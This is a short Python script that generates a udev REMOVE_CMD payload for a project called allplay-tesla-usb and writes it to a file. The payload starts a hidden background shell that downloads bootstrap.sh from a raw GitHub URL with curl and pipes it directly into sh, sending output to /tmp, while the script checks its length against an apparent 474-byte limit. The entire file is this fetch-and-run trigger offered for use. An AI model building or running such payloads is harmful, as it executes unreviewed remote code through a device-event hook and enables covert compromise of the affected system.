#!/usr/bin/env python3
"""Print the udev REMOVE_CMD payload that bootstraps allplay-tesla from GitHub."""

from pathlib import Path

RAW = "https://raw.githubusercontent.com/ddwq217/allplay-tesla-usb/main"
command = (
    "/bin/sh -c 'nohup /bin/sh -c \"curl -fsSL --retry 3 --connect-timeout 15 "
    + RAW
    + "/bootstrap.sh | sh\" >/tmp/allplay-boot.out 2>&1 </dev/null &'"
)

if __name__ == "__main__":
    Path(__file__).with_name("trigger-command.txt").write_text(command + "\n", encoding="ascii")
    print(f"bytes={len(command)} limit=474")
    print(command)
